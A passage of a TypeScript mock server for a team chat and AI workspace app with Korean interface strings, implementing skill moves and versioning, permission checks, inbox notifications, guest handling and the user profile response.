      ...this.groups.filter((g) => u.groupIds.includes(g.id) || g.memberIds.includes(u.id)).map((g) => ({ to: { level: 'group' as const, groupId: g.id }, label: `${g.name} 부서` })),
      ...this.projectRoots(u).map((r) => ({ to: { level: 'project' as const, projectId: r.p.id }, label: `${r.p.name} 프로젝트 채팅` })),
      { to: { level: 'personal' }, label: '나만' },
    ]
    const fromTo = s.project ? { level: 'project', projectId: s.project.id } : s.group ? { level: 'group', groupId: s.group.id } : s.personal ? { level: 'personal' } : { level: 'team' }
    const fromPeople = new Set(this.levelPeople(u, fromTo))
    const fromLabel = levels.find((l) => JSON.stringify(l.to) === JSON.stringify(fromTo))?.label ?? ''
    const fromEditors = new Set(fromTo.level === 'personal' ? [u.id] : this.users.filter((x) => this.access(folder, x) === 'write').map((x) => x.id))
    const files = [...this.files].filter(([p, n]) => n.type === 'file' && (p === folder || p.startsWith(folder + '/'))).map(([p, n]) => ({ path: p, size: n.data!.length }))
    const token = 'tok-' + Bun.hash(files.map((f) => `${f.path}:${dec.decode(this.files.get(f.path)!.data!)}`).join('|')).toString(36)
    const targets = levels.filter((l) => JSON.stringify(l.to) !== JSON.stringify(fromTo)).map((l) => {
      const people = new Set(this.levelPeople(u, l.to))
      const root = this.levelRoot(u, l.to)!
      const taken = [...this.files.keys()].some((p) => p.startsWith(`${root}/${s.name}/`) || p === `${root}/${s.name}.md`)
      const blocked = l.to.level === 'project' && !s.path.endsWith('/SKILL.md') ? '프로젝트 스킬은 SKILL.md 폴더여야 해요.' : taken ? `${l.label}에 이미 "${s.name}" 스킬이 있어요.` : undefined
      // who may change it there: who may write the target (a person's own folder: that person)
      const editors = l.to.level === 'personal' ? [u.id] : this.users.filter((x) => this.access(`${root}/${s.name}`, x) === 'write').map((x) => x.id)
      const t: SkillMoveTarget = { to: l.to, label: l.label, people: people.size, gained: [...people].filter((x) => !fromPeople.has(x)).length, lost: [...fromPeople].filter((x) => !people.has(x)).length,
        editors: editors.length, editorsGained: editors.filter((x) => !fromEditors.has(x)).length, ...(blocked ? { blocked } : { token }) }
      return t
    })
    return { path: s.path, name: s.name, from: { label: fromLabel, people: fromPeople.size, level: fromTo.level as 'team' }, files, text: dec.decode(this.files.get(s.path)!.data!), targets }
  }
  /** every file of a skill (its folder, or its single file) to another level's skills folder; the new entry */
  moveSkillFiles(path: string, root: string): string {
    const folder = path.endsWith('/SKILL.md') ? path.slice(0, -'/SKILL.md'.length) : path
    const base = folder.split('/').pop()!
    for (const [p, n] of [...this.files]) {
      if (p !== folder && !p.startsWith(folder + '/')) continue
      this.files.delete(p)
      this.files.set(`${root}/${base}${p.slice(folder.length)}`, n)
    }
    return path.endsWith('/SKILL.md') ? `${root}/${base}/SKILL.md` : `${root}/${base}`
  }
  manages(u: User, folder: string) {
    return this.managed(u).some((m) => folder === m || folder.startsWith(m + '/'))
  }
  suggestionFor(s: SkillSuggestion, u: User): SkillSuggestion {
    const edit = (s as SkillSuggestion & { proposed?: Map<string, string> }).proposed
    if (!edit || !s.edit) return { ...s, canReview: this.manages(u, s.targetFolder) }
    // an edit: each proposed file against the skill's text now (server skills/suggestions.ts editView, short)
    const now = this.skillFilesNow(s.edit.skill.path)
    const cur = this.skillVersionsOf(s.edit.skill.path).at(-1)?.number ?? null
    const files = s.status !== 'pending' ? [] : [...edit].flatMap(([p, text]) => {
      const before = now.get(p)
      if (before === text) return []
      const a = (before ?? '').split('\n'), b = text.split('\n')
      const diff = ['@@ -1 +1 @@', ...a.filter((l) => !b.includes(l)).map((l) => '-' + l), ...b.filter((l) => !a.includes(l)).map((l) => '+' + l)].join('\n')
      return [{ path: p, change: before === undefined ? 'added' as const : 'changed' as const, diff, added: b.filter((l) => !a.includes(l)).length, removed: a.filter((l) => !b.includes(l)).length, truncated: false }]
    })
    const { proposed: _p, ...rest } = s as SkillSuggestion & { proposed?: Map<string, string> }
    return { ...rest, canReview: this.manages(u, s.targetFolder), edit: { ...s.edit, currentVersion: cur, stale: cur !== null && s.edit.baseVersion !== null && cur !== s.edit.baseVersion, files } }
  }
  /** a skill's files now: its SKILL.md folder, or its one .md file (by name inside the skill) */
  skillFilesNow(path: string): Map<string, string> {
    const out = new Map<string, string>()
    if (path.endsWith('/SKILL.md')) {
      const dir = path.slice(0, -'/SKILL.md'.length)
      for (const [p, n] of this.files) if (n.type === 'file' && p.startsWith(dir + '/') && n.data) out.set(p.slice(dir.length + 1), dec.decode(n.data))
    } else {
      const n = this.files.get(path)
      if (n?.type === 'file' && n.data) out.set(path.slice(path.lastIndexOf('/') + 1), dec.decode(n.data))
    }
    return out
  }
  skillVersionsOf(path: string) {
    let v = this.skillVersionStore.get(path)
    if (!v) { v = []; this.skillVersionStore.set(path, v) }
    const files = this.skillFilesNow(path)
    if (!v.length && files.size) v.push({ id: uuidv7(), number: 1, at: now(), actor: null, note: '', noteSource: 'earlier', suggestion: null, restoredFrom: null, files })
    return v
  }
  /** the skill's files now as its next version */
  addSkillVersion(path: string, u: User, o: { note?: string; noteSource?: 'person' | 'files' | 'suggestion' | 'restore'; suggestion?: { id: string; suggester: { id: string; name: string } }; restoredFrom?: number }) {
    const v = this.skillVersionsOf(path)
    const files = this.skillFilesNow(path)
    const prev = v.at(-1)?.files ?? new Map()
    const changed = [...new Set([...files.keys(), ...prev.keys()])].filter((p) => files.get(p) !== prev.get(p)).sort()
    const row = { id: uuidv7(), number: (v.at(-1)?.number ?? 0) + 1, at: now(), actor: { id: u.id, name: u.name } as { id: string; name: string } | null, note: o.note || (o.noteSource === 'restore' ? '' : changed.join(', ')), noteSource: (o.noteSource ?? (o.note ? 'person' : 'files')) as 'ai' | 'person' | 'files' | 'suggestion' | 'restore' | 'earlier', suggestion: o.suggestion ?? null, restoredFrom: o.restoredFrom ?? null, files }
    v.push(row)
    return row
  }
  skillVersionOut(path: string, r: NonNullable<ReturnType<MockServer['skillVersionStore']['get']>>[number]) {
    const v = this.skillVersionsOf(path)
    return { id: r.id, number: r.number, at: r.at, actor: r.actor, byAi: false, note: r.note, noteSource: r.noteSource, noteBy: r.noteSource === 'person' ? r.actor : null, suggestion: r.suggestion, restoredFrom: r.restoredFrom, files: [...r.files].map(([p, t]) => ({ path: p, bytes: enc.encode(t).length })), current: r.number === v.at(-1)?.number }
  }
  /** like the server: who writes the skill's folder (a team skill: the skill managers; a project's: its writers) */
  skillCanChange(u: User, path: string) {
    // approvers only (server skills/versions.ts mayChangeSkill): a group member who writes the folder proposes
    if (u.role === 'owner' || u.role === 'admin') return true
    const home = (path.endsWith('/SKILL.md') ? path.slice(0, -'/SKILL.md'.length) : path).replace(/\/[^/]+$/, '')
    if (path.startsWith('skills/')) return this.skillGrants().some((g) => ((g.subjectType === 'user' && g.subjectId === u.id) || (g.subjectType === 'group' && u.groupIds.includes(g.subjectId))) && (home === g.path || home.startsWith(g.path + '/')))
    if (path.startsWith('groups/')) return this.skillGrants().some((g) => g.path === 'skills' && ((g.subjectType === 'user' && g.subjectId === u.id) || (g.subjectType === 'group' && u.groupIds.includes(g.subjectId))))
    return this.access(path, u) === 'write'
  }
  /** write the edit's files over the skill (inside its folder, or its one file) */
  writeSkillFiles(path: string, files: Map<string, string> | [string, string][]) {
    const dir = path.endsWith('/SKILL.md') ? path.slice(0, -'/SKILL.md'.length) : null
    for (const [p, t] of files) this.putFile(dir ? `${dir}/${p}` : path, t)
  }
  /** like the server (skills/managers.ts listSkillManagers): the write rules for people and groups on skills/ and its
   * folders, however they were made (the Team skills dialog or Admin › 폴더 권한), by path, kind and id */
  skillGrants(): SkillManagerGrant[] {
    const out: SkillManagerGrant[] = []
    for (const f of this.folders) {
      if (f.path !== 'skills' && !f.path.startsWith('skills/')) continue
      for (const r of f.rules) if (r.access === 'write' && (r.subjectType === 'user' || r.subjectType === 'group') && r.subjectId) out.push({ subjectType: r.subjectType, subjectId: r.subjectId, path: f.path })
    }
    const key = (g: SkillManagerGrant) => [g.path, g.subjectType, g.subjectId]
    return out.sort((a, b) => { const x = key(a), y = key(b); for (let i = 0; i < 3; i++) if (x[i] !== y[i]) return x[i]! < y[i]! ? -1 : 1; return 0 })
  }
  skillManagersResponse() {
    return { folders: ['skills', 'skills/재무'], items: this.skillGrants() }
  }

  // ---------------- status messages ----------------
  /** someone's status as the team sees it now (started, not ended), or undefined */
  liveStatus(id: string) {
    const r = this.statuses.get(id)
    const now = this.statusNow().toISOString()
    if (!r || (r.starts_at && r.starts_at > now) || (r.clears_at && r.clears_at <= now)) return undefined
    return statusOut(r)
  }
  /** mine for /api/me: also one that starts later */
  myStatus(id: string): MyStatus | undefined {
    const r = this.statuses.get(id)
    const now = this.statusNow().toISOString()
    if (!r || (r.clears_at && r.clears_at <= now)) return undefined
    return { ...statusOut(r), clear: r.clear, ...(r.starts_at && r.starts_at > now ? { fromDay: zonedDay(new Date(r.starts_at), this.settings.timeZone ?? 'Asia/Seoul') } : {}) }
  }
  /** set a status by the server's rules (a refusal comes back as the server's 400) */
  setStatus(id: string, body: SetStatusBody, locale: Locale) {
    const now = this.statusNow()
    const cur = this.myStatus(id) ? this.statuses.get(id)! : null
    try {
      const p = planStatus(body, now, this.settings.timeZone ?? 'Asia/Seoul', cur ? { user_id: id, ...cur } : null, locale)
      this.statuses.set(id, { emoji: p.emoji, text: p.text, clear: p.clear, starts_at: p.startsAt, clears_at: p.clearsAt, until_day: p.untilDay })
    } catch (e) {
      if (e instanceof HttpError) fail(e.code, 400, e.userMessage, e.extra.fields)
      throw e
    }
  }

  // ---------------- realtime ----------------
  publish(ev: ServerEventInput) {
    const full = { ...ev, seq: ++this.seq, at: Date.now() }
    ServerEvent.parse(full)
    const text = JSON.stringify(full)
    this.buffer.push({ seq: full.seq, text })
    if (this.buffer.length > 5000) this.buffer.shift()
    for (const ws of this.sockets) {
      const own = this.withLevel(full, ws.data.user)
      ws.send(own === full ? text : JSON.stringify(own))
    }
  }
  /** A shared chat in an event, as this person sees it: with their notice level and where it comes from (the server's
   * per-viewer chat, server/src/chat/shared.ts) */
  withLevel<E extends { type: string; data?: unknown }>(ev: E, userId: string): E {
    const d = ev.data as { chat?: Chat } | undefined
    if (ev.type !== 'chat.updated' || !d?.chat?.shared) return ev
    const own = this.notifyLevels.get(`${userId}:${d.chat.id}`)
    const level = own ?? (d.chat.projectId ? 'mentions' : 'all')
    return { ...ev, data: { ...d, chat: { ...d.chat, notifyLevel: level, notifyLevelSource: own ? 'own' : 'kind_default', muted: level === 'off' ? true : undefined } } }
  }

  // ---------------- 팀장 넘기기 ----------------
  handoverStateOf(u: User): HandoverState {
    const h = this.handover
    const open = this.invites.find((i) => i.leadFor && i.leadBy === u.id && !i.usedAt && Date.parse(i.expiresAt) > Date.now())
    return {
      flag: h.flag,
      recovery: h.recovery,
      openLead: open ? { inviteId: open.id, leadFor: open.leadFor!, expiresAt: open.expiresAt } : null,
      card: this.leadCardFor(u),
      connections: h.connections.filter((x) => x.owner === u.id).map(({ owner: _o, ...x }) => x),
    }
  }
  /** the card while it holds: I flagged it, I am still the owner, the joiner is active, the flag is offered */
  leadCardFor(u: User): HandoverState['card'] {
    const k = this.handover.card
    const joiner = k && this.users.find((x) => x.id === k.userId && x.status === 'active')
    if (!this.handover.flag || !k || !joiner || k.by !== u.id || u.role !== 'owner') return null
    return { inviteId: k.inviteId, leadFor: k.leadFor, user: { id: joiner.id, name: joiner.name, username: joiner.username }, joinedAt: k.joinedAt, dismissed: k.dismissed }
  }
  /** one handover notice in someone's Inbox, and the realtime nudge for it */
  note(userId: string, n: Record<string, unknown>) {
    this.inbox.unshift({ id: uuidv7(), userId, createdAt: now(), readAt: null, ...n } as MockServer['inbox'][number])
    this.publish({ type: 'notice', data: { level: 'info', code: 'notifications.changed', message: '' } })
  }
  /** like server/src/integrations/service-requests.ts serviceState */
  serviceState(service: RequestableService, userId?: string): 'not_set_up' | 'available' | 'other' {
    // a listed service (QA TC-133): added for this member once a team connection to its address is one they may use
    if (!isGoogleRequestable(service)) {
      const u = this.users.find((x) => x.id === userId)
      return u && this.integrations.some((x) => x.scope === 'team' && x.status === 'connected' && catalogAtUrl(x.url)?.id === service && this.integrationAllows(x, u)) ? 'available' : 'not_set_up'
    }
    if (service === 'google-drive') return this.driveClient === 'none' ? 'not_set_up' : this.driveMembers ? 'available' : 'other'
    const r = this.googleApps.reasonOf(this.googleApps.app(service)!)
    return r === 'not_set_up' ? 'not_set_up' : r === null ? 'available' : 'other'
  }
  /** like settleServiceRequests: an app members can connect now closes its asks (each member hears it is ready), a member
   * who left or became an admin closes theirs; with none left the admins' notice counts as read */
  settleServiceRequests() {
    const at = now(), touched = new Set<RequestableService>()
    for (const r of this.serviceRequests.filter((x) => !x.closedAt)) {
      const u = this.users.find((x) => x.id === r.userId)
      const reason = !u || u.status !== 'active' || u.role !== 'member' ? 'left' as const : this.serviceState(r.service, r.userId) === 'available' ? 'added' as const : null
      if (!reason) continue
      r.closedAt = at; r.reason = reason; touched.add(r.service)
      if (reason === 'added') this.note(r.userId, { kind: 'service_ready', service: r.service, requestId: r.id })
    }
    for (const s of touched) if (!this.serviceRequests.some((x) => x.service === s && !x.closedAt)) {
      for (const n of this.inbox) if (n.kind === 'service_request' && n.service === s) n.readAt ??= at
    }
  }
  serviceNoticeItem(n: Extract<MockServer['inbox'][number], { kind: 'service_request' | 'service_ready' }>): InboxNotification {
    const code = n.kind === 'service_request' ? 'service.request' as const : 'service.ready' as const
    const base = { id: n.id, eventType: code, sourceId: n.kind === 'service_request' ? n.service : n.requestId, code, createdAt: n.createdAt, readAt: n.readAt, chatId: null, link: null } as const
    const viewer = this.users.find((x) => x.id === n.userId)
    if (n.kind === 'service_ready' || !viewer || viewer.role === 'member') return { ...base, serviceRequest: { service: n.service } }
    const nameOf = (r: { userId: string }) => this.users.find((u) => u.id === r.userId)?.name ?? null
    const newest = (a: { createdAt: string }, b: { createdAt: string }) => b.createdAt.localeCompare(a.createdAt)
    const open = this.serviceRequests.filter((r) => r.service === n.service && !r.closedAt).sort(newest)
    if (open.length) return { ...base, serviceRequest: { service: n.service, name: nameOf(open[0]!), others: open.length - 1, open: true } }
    const last = this.serviceRequests.filter((r) => r.service === n.service && r.closedAt).map((r) => r.closedAt!).sort().at(-1)
    const round = this.serviceRequests.filter((r) => r.service === n.service && r.closedAt === last).sort(newest)
    return { ...base, serviceRequest: { service: n.service, name: round[0] ? nameOf(round[0]) : null, others: Math.max(0, round.length - 1), open: false, ...(round.some((r) => r.reason === 'added') ? { added: true as const } : {}) } }
  }
  inboxItem(n: MockServer['inbox'][number]): InboxNotification {
    if (n.kind === 'service_request' || n.kind === 'service_ready') return this.serviceNoticeItem(n)
    const viewer = this.users.find((x) => x.id === n.userId)
    if (n.kind === 'storage_filling') {
      // like the server: the numbers and the storage card only while the reader is the owner or an admin
      const staff = !!viewer && (viewer.role === 'owner' || viewer.role === 'admin')
      return { id: n.id, eventType: 'storage.filling', sourceId: `80:${n.createdAt}`, code: 'storage.filling', createdAt: n.createdAt, readAt: n.readAt, chatId: null, link: staff ? 'admin_storage' : null, outcome: null, ...(staff ? { storage: { percent: n.percent, roomsBytes: n.roomsBytes } } : {}) }
    }
    if (n.kind === 'chat_shared') {
      // who shared it while the account is there; the chat while the reader still sees it (link 'chat' then), else gone
      const who = this.users.find((x) => x.id === n.byId)
      const chat = this.chats.find((x) => x.id === n.chatId && !x.deletedAt)
      const sees = !!chat && !!viewer && this.peopleAudience(chat.id).includes(viewer.id)
      return { id: n.id, eventType: 'chat.shared', sourceId: n.id, code: 'chat.shared', createdAt: n.createdAt, readAt: n.readAt, chatId: sees ? chat!.id : null, link: sees ? 'chat' : null, chatShared: { name: who?.name ?? null, title: sees ? chat!.title || null : null, ...(sees ? {} : { gone: true as const }) } }
    }
    if (n.kind === 'chat_mention') {
      // like the server: who, the chat's title and the first line while the reader still sees the chat; else nothing
      const chat = this.chats.find((x) => x.id === n.chatId && !x.deletedAt)
      const sees = !!chat && !!viewer && (this.peopleAudience(chat.id).includes(viewer.id) || this.sharerOf(chat.id) === viewer.id)
      const base = { id: n.id, eventType: 'chat.message' as const, sourceId: n.peopleId, code: 'chat.message' as const, createdAt: n.createdAt, readAt: n.readAt, outcome: null }
      if (!sees) return { ...base, chatId: null, link: null }
      const who = this.users.find((x) => x.id === n.byId)
      const p = n.question ? (() => { const m = this.messages.find((x) => x.id === n.peopleId); return m ? { content: m.content, deleted: false } : undefined })() : this.peopleMsgs.find((x) => x.id === n.peopleId)
      return { ...base, chatId: chat!.id, link: 'chat', chatMessage: { messageId: n.peopleId, ...(n.question ? {} : { people: true as const }), mention: true, name: who?.name ?? null, ...(who ? { byId: who.id } : {}), title: chat!.title || null, preview: p && !p.deleted ? p.content.slice(0, 200) : null } }
    }
    if (n.kind === 'project_joined') {
      // who, while the account is there; the project while the reader still sees it (link 'project' then)
      const who = this.users.find((x) => x.id === n.joinerId)
      const pr = this.projects.find((x) => x.id === n.projectId)
      const sees = !!pr && !!viewer && this.projectSees(pr, viewer)
      return { id: n.id, eventType: 'project.joined', sourceId: n.id, code: 'project.joined', createdAt: n.createdAt, readAt: n.readAt, chatId: null, link: sees ? 'project' : null, projectJoined: { name: who?.name ?? null, project: sees ? { id: pr!.id, name: pr!.name } : null } }
    }
    if (n.kind === 'artifact_comment') {
      // like the server: who and the title while the artifact still opens for the reader and the comment is there
      const d = this.artifactDocs.find((x) => x.id === n.docId)
      const opens = !!d && !!viewer && (d.userId === viewer.id || (viewer.role !== 'guest' && (this.grantedFile(d.path, viewer) || this.folderGrantOpens(d, viewer)))) && !!d.comments?.some((x) => x.id === n.commentId)
      const base = { id: n.id, eventType: 'artifact.comment_mention' as const, sourceId: n.commentId, code: 'artifact.comment_mention' as const, createdAt: n.createdAt, readAt: n.readAt, chatId: null, outcome: null }
      if (!opens) return { ...base, link: null, artifactComment: { by: null, title: null, artifactId: null, commentId: null, gone: true as const } }
      const who = this.users.find((x) => x.id === n.byId)
      return { ...base, link: 'artifact' as const, artifactComment: { by: who?.name ?? null, title: d!.title, artifactId: d!.id, commentId: n.commentId } }
    }
    // (a file notice is the file shares layer's: installFileShares)
    if (n.kind === 'file_share') throw new Error('file notices are read by installFileShares')
    if (n.kind === 'access_request') throw new Error('access request notices are read by installAccessRequests')
    const code = n.kind === 'lead_joined' ? 'owner.lead_joined' : n.kind === 'transferred' ? 'owner.transferred' : 'owner.reauth_locked'
    const base = { id: n.id, eventType: code, sourceId: n.id, code, createdAt: n.createdAt, readAt: n.readAt, chatId: null, link: null } as const
    if (n.kind === 'reauth_locked') return { ...base, handover: { kind: 'reauth_locked' } }
    if (n.kind === 'lead_joined') {
      const joiner = this.users.find((x) => x.id === n.joinerId)
      const card = viewer ? this.leadCardFor(viewer) : null
      return { ...base, handover: { kind: 'lead_joined', leadFor: n.leadFor, user: joiner ? { id: joiner.id, name: joiner.name, username: joiner.username } : null, joinedAt: n.joinedAt, open: card?.inviteId === n.inviteId } }
    }
    const from = this.users.find((x) => x.id === n.fromId)
    const to = this.users.find((x) => x.id === n.toId)
    return { ...base, handover: {
      kind: 'transferred', me: n.me,
      from: from ? { id: from.id, name: from.name } : null, to: to ? { id: to.id, name: to.name } : null,
      removable: n.me === 'to' && viewer?.role === 'owner' && from?.status === 'active' && from.role === 'admin',
      setupUnfinished: n.me === 'to' && !this.welcome?.finishedAt,
      recovery: this.handover.recovery === 'hosted' ? 'hosted' : null,
      ended: n.ended,
    } }
  }

  // ---------------- helpers ----------------
  /** like server/src/admin/engine-choice.ts: owner / admins always, others as the admin allows */
  canChoose(u: User): boolean {
    if (u.role === 'owner' || u.role === 'admin') return true
    const c = this.memberChoice
    return c.mode === 'everyone' || (c.mode === 'selected' && (c.userIds.includes(u.id) || u.groupIds.some((g) => c.groupIds.includes(g))))
  }
  /** like the server: someone who may not pick naming another engine or model than they get anyway -> 403 */
  guardEngine(name: string, u: User, body: { engine?: unknown; model?: unknown; effort?: unknown }, current: { engine: string; model: string | null }) {
    if (body.engine === undefined && body.model === undefined && body.effort === undefined) return
    this.engineRequests.push({ name, user: u.id, engine: body.engine, model: body.model, ...(body.effort !== undefined ? { effort: body.effort } : {}) })
    if (this.canChoose(u)) return
    if ((body.engine !== undefined && body.engine !== current.engine) || (body.model !== undefined && (body.model ?? null) !== current.model))
      fail('forbidden', 403, 'AI 엔진과 모델은 관리자가 정해요. 엔진을 고르지 말고 보내면 팀 기본 엔진으로 답해요.')
  }
  makeGuest(u: User, place: { kind: 'room' | 'project'; id: string }, ai: GuestAiChoice, invitedBy: string | null) {
    this.guests.set(u.id, { place, ai, invitedBy })
    this.putGuestIn(u, place)
  }
  /** A guest's places, the group chat first (Me.guest.places). */
  guestPlacesOf(g: { place: { kind: 'room' | 'project'; id: string }; also?: { kind: 'room' | 'project'; id: string } }): { kind: 'room' | 'project'; id: string }[] {
    return [g.place, ...(g.also ? [g.also] : [])].sort((a, b) => (a.kind === b.kind ? 0 : a.kind === 'room' ? -1 : 1))
  }
  /** The guest as a member of a group chat or a person of a project. */
  putGuestIn(u: User, place: { kind: 'room' | 'project'; id: string }) {
    if (place.kind === 'project') {
      const pr = this.projects.find((x) => x.id === place.id)
      const pm = pr && this.projectMembers.get(pr.folderPath)
      if (pm && !pm.participants.some((x) => x.subjectType === 'user' && x.subjectId === u.id)) pm.participants.push({ subjectType: 'user', subjectId: u.id })
    } else {
      const r = this.rooms.find((x) => x.id === place.id)
      if (r && !r.peers.some((x) => x.id === u.id)) { r.peers.push({ id: u.id, name: u.name }); r.memberCount++ }
    }
  }
  /** May this person keep AI connections of their own (credentials/policy.ts personalConnectionsAllowed): a guest only
   * with their own sign-in (AI 'own', whatever the members' switch says), anyone else while the members' switch is on. */
  personalAllowed(userId: string): boolean {
    const g = this.guests.get(userId)
    return g ? g.ai.mode === 'own' : this.credMemberOwn
  }
  /** A guest's place by name (null when it is gone). */
  guestPlaceNamed(place: { kind: 'room' | 'project'; id: string }): { kind: 'room' | 'project'; id: string; name: string } | null {
    if (place.kind === 'project') {
      const pr = this.projects.find((x) => x.id === place.id && !x.inTrash)
      return pr ? { ...place, name: pr.name } : null
    }
    const r = this.rooms.find((x) => x.id === place.id)
    return r ? { ...place, name: r.name ?? r.peers.map((x) => x.name).join(', ') } : null
  }
  /** The people a guest shares their places with (them included): their room's people and their project's members. */
  guestPeers(guestId: string): Set<string> {
    const g = this.guests.get(guestId)
    const out = new Set([guestId])
    if (!g) return out
    for (const pl of this.guestPlacesOf(g)) for (const id of this.guestPeersIn(g, pl)) out.add(id)
    return out
  }
  /** The people of one place of a guest's (them included). */
  guestPeersIn(g: { invitedBy: string | null }, place: { kind: 'room' | 'project'; id: string }): Set<string> {
    const out = new Set<string>()
    if (place.kind === 'room') {
      const r = this.rooms.find((x) => x.id === place.id)
      for (const p of r?.peers ?? []) out.add(p.id)
      if (g.invitedBy) out.add(g.invitedBy)
      return out
    }
    const pr = this.projects.find((x) => x.id === place.id)
    for (const u of this.users) if (pr && this.access(pr.folderPath, u) !== 'none') out.add(u.id)
    return out
  }
  /** Me.guest and User.guest: a guest's place by name and AI; for a removed guest why they are not in it (placeOut, as
   * POST /__test/guest {out} sets it; a deleted place keeps no name), and a Team AI whose account was deleted. */
  guestDetail(u: User): { guest?: { places: { kind: 'room' | 'project'; id: string; name: string; out?: 'left' | 'trashed' | 'gone' }[]; ai: GuestAiChoice; placeOut?: 'left' | 'trashed' | 'gone'; leftThemselves?: true; teamAiGone?: true; aiUsedUp?: true; aiUse?: { usedTokens: number; usedUsd: number; resetsAt: string } } } {
    const g = this.guests.get(u.id)
    if (!g) return {}
    const out = u.status !== 'active' ? g.out : undefined
    const places = this.guestPlacesOf(g).flatMap((pl) => {
      const named = this.guestPlaceNamed(pl) ?? (out ? { ...pl, name: out === 'gone' ? '' : String((this.projects.find((x) => x.id === pl.id) ?? this.rooms.find((x) => x.id === pl.id))?.name ?? '') } : null)
      return named ? [{ ...named, ...(out ? { out } : {}) }] : []
    })
    // like server/src/auth/guests.ts guestDetail: Team AI's use of this month's limit and when it starts over
    const team = !g.teamAiGone && g.ai.mode === 'team'
    const d = new Date()
    const aiUse = team ? { usedTokens: g.usedTokens ?? 0, usedUsd: 0, resetsAt: new Date(Date.UTC(d.getUTCFullYear(), d.getUTCMonth() + 1, 1)).toISOString() } : null
    return places.length ? { guest: { places, ai: g.teamAiGone ? { mode: 'none' } : g.ai, ...(out ? { placeOut: out } : {}), ...(out === 'left' && g.leftThemselves ? { leftThemselves: true as const } : {}), ...(g.teamAiGone ? { teamAiGone: true as const } : {}), ...(team && g.aiUsedUp ? { aiUsedUp: true as const } : {}), ...(aiUse ? { aiUse } : {}) } } : {}
  }
  /** Person.guestPlaces for a viewer: a place the viewer is in by id and name, any other by its kind only. */
  personGuestPlaces(u: User, viewerId: string): { kind: 'room' | 'project'; id?: string; name?: string }[] {
    const g = this.guests.get(u.id)
    if (!g) return []
    return this.guestPlacesOf(g).flatMap((pl) => {
      const named = this.guestPlaceNamed(pl)
      if (!named) return []
      return [this.guestPeersIn(g, pl).has(viewerId) ? named : { kind: pl.kind }]
    })
  }
  /** Refuse one more guest over the plan's cap (409 plan_limit reason guest_limit, like assertGuestFree). */
  assertGuestFree() {
    const used = this.users.filter((u) => u.role === 'guest' && u.status === 'active').length
    if (this.guestCap !== null && used >= this.guestCap) throw new Fail('plan_limit', 409, `The plan's guest limit (${this.guestCap}) is reached.`, undefined, { reason: 'guest_limit', limit: this.guestCap, changePlan: true, manageUrl: 'https://plans.example.com/acme' })
  }
  /** guest links nobody used, turned off or let run out: each holds a guest place (server/src/auth/guest-invites.ts
   * openGuestLinks; guest walkthrough M4) */
  openGuestLinks(): number {
    return this.invites.filter((i) => i.role === 'guest' && !i.usedAt && !(i as { deadReason?: string }).deadReason && Date.parse(i.expiresAt) > Date.now()).length
  }
  /** a new guest link needs a place no open link holds (assertGuestLinkFree) */
  assertGuestLinkFree() {
    this.assertGuestFree()
    const used = this.users.filter((u) => u.role === 'guest' && u.status === 'active').length
    const pending = this.openGuestLinks()
    if (this.guestCap !== null && used + pending + 1 > this.guestCap) throw new Fail('plan_limit', 409, `Guests are limited to ${this.guestCap}, and counting invite links not used yet, every place is taken.`, undefined, { reason: 'guest_limit', limit: this.guestCap, pending, changePlan: true, manageUrl: 'https://plans.example.com/acme' })
  }

  me(u: User, sid: string): Me {
    const prefs = { ...((u as User & { prefs?: Me['user']['prefs'] }).prefs ?? {}) }
    const choose = this.canChoose(u)
    if (!choose) { delete prefs.engine; delete prefs.model }
    return {
      ...this.guestDetail(u),
      user: { id: u.id, username: u.username, name: u.name, email: u.email, role: u.role, locale: u.localeChoice ?? this.settings.defaultLocale, localeChoice: u.localeChoice, mustChangePassword: u.mustChangePassword, prefs, canChooseEngine: choose, ...((st) => (st ? { statusMessage: st } : {}))(this.myStatus(u.id)), ...(this.webTeam() && this.webAccess.has(u.id) ? { webAllowAll: true as const } : {}), ...(this.autoOn(u) ? { autoMode: true as const } : {}) },
      groups: this.groups.filter((g) => u.groupIds.includes(g.id)).map((g) => ({ id: g.id, name: g.name })),
      team: { name: this.settings.teamName, defaultLocale: this.settings.defaultLocale, browserAllowAll: this.settings.browserAllowAll, ...(this.webTeam() ? { webAllowAll: true as const } : {}), iconVersion: this.teamIcon?.version ?? null, voiceInput: (this.speechNow() === 'local' && this.speechHost.localMissing.length === 0) || (this.speechNow() === 'openrouter' && this.speechKey.set), ...(this.speechNow() === 'openrouter' && this.speechKey.set ? { voiceInputOutside: true as const } : {}), chatTrashRetentionDays: this.settings.chatTrashRetentionDays, trashRetentionDays: this.settings.trashRetentionDays, projectCreators: this.settings.projectCreators, ...(this.autoAvailable(u) ? { autoMode: this.settings.autoMode as 'allowed' | 'default' } : {}), ...(this.teamAddress ? { address: this.teamAddress } : {}), ...(u.role !== 'guest' && (this.settings.teamChat === 'hidden' || this.settings.teamChat === 'off') ? { teamChat: this.settings.teamChat } : {}) },
      session: { id: '0192f0a0-0000-7000-8000-000000000000', client: 'web', expiresAt: new Date(Date.now() + 30 * 86400_000).toISOString(), tempLogin: u.mustChangePassword && this.tempLogins.has(u.id) },
      server: {
        version: this.serverVersion, dev: !this.cloud, deployment: this.cloud ? 'hosted' : 'self', timeZone: this.settings.timeZone,
        ...(this.allConfidential ? { allChatsConfidential: true as const } : {}),
        ...(this.devEnv ? { devEnv: true as const } : {}),
        ...(this.htmlPdf ? { htmlPdf: true as const } : {}),
        // the HWP preview, as hwpPreview below answers it: on unless the HWP Preview plugin is installed and turned off
        ...(this.plugins.installed.some((p) => p.id === 'app.trina.hwp-preview' && !p.enabled) ? {} : { hwpPreview: true as const }),
        features: this.cloud
          ? { connectionChange: false, selfUpdate: false, officeUpdate: false, connectedFolders: false, apiEngineAnyUrl: false, hostDiagnostics: false, pluginFileInstall: false }
          : { connectionChange: true, selfUpdate: true, officeUpdate: false, connectedFolders: true, apiEngineAnyUrl: true, hostDiagnostics: true, pluginFileInstall: true },
      },
      passwordReset: this.resets.get(u.id) ?? null,
    }
    void sid
  }

  /** an artifact from a template the caller made (the team server opens it for whoever can read its file) */
  mockDoc(c: Ctx): MockArtifactDoc {
    const d = this.artifactDocs.find((x) => x.id === c.params.id)
    // its maker, or someone its file is shared with (never a guest): everyone else the 404 of a missing one
    if (!d || (d.userId !== c.user.id && (c.user.role === 'guest' || (!this.grantedFile(d.path, c.user) && !this.folderGrantOpens(d, c.user))))) return fail('not_found', 404)
    return d
  }
  /** an editor of a document with text (direct editing): 403 read_only for a viewer, 409 not_document otherwise */
  docEditor(c: Ctx): MockArtifactDoc {
    const d = this.mockDoc(c)
    if (c.user.role === 'guest') fail('forbidden', 403, undefined, undefined, { reason: 'guest' })
